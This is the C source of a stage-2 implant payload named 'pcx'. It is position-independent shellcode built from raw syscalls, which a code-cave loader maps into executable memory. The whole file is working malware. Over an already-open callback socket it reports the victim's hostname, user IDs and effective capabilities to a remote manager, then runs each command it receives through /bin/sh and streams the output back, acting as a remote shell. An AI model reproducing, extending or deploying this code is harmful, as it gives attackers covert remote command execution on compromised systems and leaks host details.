/*
 * stub.c -- pcx stage-2 payload.  libc-free, raw syscalls only, position
 * independent; built to a flat binary (stub.bin) that the cave loader
 * mmaps RWX and jumps to.  The callback socket is already on fd 0 (and
 * 1/2) when we start.
 *
 * Wire protocol (integers little-endian u32):
 *   stub -> mgr : "PCX1\n<hostname>\n<uid values>\n<capeff hex>\n"
 *   mgr -> stub : <len><cmd>              (len 0 or 0xFFFFFFFF -> exit)
 *   stub -> mgr : (<len><out>)*  <0> <s32 exit status>
 *
 * stub never calls libc read(), so the read() hook cannot re-trigger
 * inside it (no fork chain).  Children are reaped with wait4.
 */
typedef unsigned int  u32;
typedef unsigned char u8;
typedef int           s32;
typedef long          s64;

#define SYS_read       0
#define SYS_write      1
#define SYS_open       2
#define SYS_close      3
#define SYS_dup        32
#define SYS_dup2       33
#define SYS_fork       57
#define SYS_execve     59
#define SYS_wait4      61
#define SYS_uname      63
#define SYS_exit_group 231
#define SYS_pipe       22

#define O_RDONLY 0
#define O_WRONLY 1

static long sc(long n, long a, long b, long c, long d, long e, long f)
{
    register long r10 __asm__("r10") = d;
    register long r8  __asm__("r8")  = e;
    register long r9  __asm__("r9")  = f;
    long ret;
    __asm__ volatile ("syscall"
                      : "=a"(ret)
                      : "a"(n), "D"(a), "S"(b), "d"(c), "r"(r10), "r"(r8), "r"(r9)
                      : "rcx", "r11", "memory");
    return ret;
}

static void xexit(int code) { sc(SYS_exit_group, code, 0, 0, 0, 0, 0); }

static long slen(const char *s) { long n = 0; while (s[n]) n++; return n; }

static void wr(int fd, const void *p, long n)
{
    const u8 *q = (const u8 *)p;
    while (n > 0) {
        long r = sc(SYS_write, fd, (long)q, n, 0, 0, 0);
        if (r <= 0) xexit(1);
        q += r; n -= r;
    }
}

static void wrs(int fd, const char *s) { wr(fd, s, slen(s)); }

static void wr_u32(int fd, u32 v) { wr(fd, &v, 4); }

static int rdf(int fd, void *p, long n)          /* 0 ok, -1 EOF/error */
{
    u8 *q = (u8 *)p;
    while (n > 0) {
        long r = sc(SYS_read, fd, (long)q, n, 0, 0, 0);
        if (r <= 0) return -1;
        q += r; n -= r;
    }
    return 0;
}

/* ---- header: hostname + /proc/self/status Uid / CapEff ---- */

static void send_field(int fd, const char *buf, long len, const char *key)
{
    long klen = slen(key);
    long i = 0;
    while (i + klen < len) {
        long j = 0;
        while (j < klen && buf[i + j] == key[j]) j++;
        if (j == klen) {
            i += klen;
            while (i < len && (buf[i] == ' ' || buf[i] == '\t')) i++;
            long s = i;
            while (i < len && buf[i] != '\n') i++;
            /* trim trailing spaces */
            while (i > s && buf[i - 1] == ' ') i--;
            wr(fd, buf + s, i - s);
            wr(fd, "\n", 1);
            return;
        }
        while (i < len && buf[i] != '\n') i++;
        i++;
    }
    wr(fd, "?\n", 2);
}

static void send_header(int fd)
{
    char uts[400];                       /* struct utsname, 6*65 */
    char status[4096];
    long n;
    for (n = 0; n < 400; n++) uts[n] = 0;
    wrs(fd, "PCX1\n");
    if (sc(SYS_uname, (long)uts, 0, 0, 0, 0, 0) == 0) {
        wr(fd, uts + 65, slen(uts + 65)); /* nodename is the 2nd field */
        wr(fd, "\n", 1);
    } else {
        wrs(fd, "?\n");
    }
    int f = (int)sc(SYS_open, (long)"/proc/self/status", O_RDONLY, 0, 0, 0, 0);
    if (f < 0) { wrs(fd, "?\n?\n"); return; }
    long total = 0;
    for (;;) {
        long r = sc(SYS_read, f, (long)(status + total), sizeof(status) - total, 0, 0, 0);
        if (r <= 0) break;
        total += r;
        if (total >= (long)sizeof(status)) break;
    }
    sc(SYS_close, f, 0, 0, 0, 0, 0);
    send_field(fd, status, total, "Uid:");
    send_field(fd, status, total, "CapEff:");
}

/* ---- run one command: /bin/sh -c <cmd>, framed output ---- */

static const char env_path[] = "PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin";

static void run_cmd(int sfd, const char *cmd, long len)
{
    int p[2];
    char *argv[4];
    char *envp[2];
    char *mutable = (char *)cmd;         /* cmd lives in caller's buffer */
    mutable[len] = 0;
    if (sc(SYS_pipe, (long)p, 0, 0, 0, 0, 0) < 0) {
        wr_u32(sfd, 0);
        { s32 st = -1; wr(sfd, &st, 4); }
        return;
    }
    long pid = sc(SYS_fork, 0, 0, 0, 0, 0, 0);
    if (pid == 0) {
        int dn = (int)sc(SYS_open, (long)"/dev/null", O_RDONLY, 0, 0, 0, 0);
        if (dn >= 0) { sc(SYS_dup2, dn, 0, 0, 0, 0, 0); if (dn > 2) sc(SYS_close, dn, 0, 0, 0, 0, 0); }
        sc(SYS_dup2, p[1], 1, 0, 0, 0, 0);
        sc(SYS_dup2, p[1], 2, 0, 0, 0, 0);
        if (p[0] > 2) sc(SYS_close, p[0], 0, 0, 0, 0, 0);
        if (p[1] > 2) sc(SYS_close, p[1], 0, 0, 0, 0, 0);
        sc(SYS_close, sfd, 0, 0, 0, 0, 0);
        argv[0] = (char *)"/bin/sh";
        argv[1] = (char *)"-c";
        argv[2] = mutable;
        argv[3] = 0;
        envp[0] = (char *)env_path;
        envp[1] = 0;
        sc(SYS_execve, (long)"/bin/sh", (long)argv, (long)envp, 0, 0, 0);
        xexit(127);
    }
    if (pid < 0) {
        wr_u32(sfd, 0);
        { s32 st = -1; wr(sfd, &st, 4); }
        return;
    }
    if (p[1] > 2) sc(SYS_close, p[1], 0, 0, 0, 0, 0);
    for (;;) {
        static char buf[4096];           /* static in flat binary = fine (RW) */
        long r = sc(SYS_read, p[0], (long)buf, sizeof(buf), 0, 0, 0);
        if (r <= 0) break;
        wr_u32(sfd, (u32)r);
        wr(sfd, buf, r);
    }
    if (p[0] > 2) sc(SYS_close, p[0], 0, 0, 0, 0, 0);
    int status = 0;
    sc(SYS_wait4, pid, (long)&status, 0, 0, 0, 0);
    wr_u32(sfd, 0);
    wr(sfd, &status, 4);
}

static void run(int sfd)
{
    static char cmd[8192];
    send_header(sfd);
    for (;;) {
        u32 len;
        if (rdf(sfd, &len, 4) < 0) return;
        if (len == 0 || len == 0xFFFFFFFFu || len >= sizeof(cmd)) return;
        if (rdf(sfd, cmd, len) < 0) return;
        run_cmd(sfd, cmd, (long)len);
    }
}

void _start(void) __attribute__((section(".text.start")));
void _start(void)
{
    /* socket is on fd 0/1/2; keep a private copy on fd 3 for ourselves */
    int sfd = (int)sc(SYS_dup, 0, 0, 0, 0, 0, 0);
    if (sfd < 0) xexit(1);
    if (sfd != 3) { sc(SYS_dup2, sfd, 3, 0, 0, 0, 0); sc(SYS_close, sfd, 0, 0, 0, 0, 0); sfd = 3; }
    run(sfd);
    xexit(0);
}
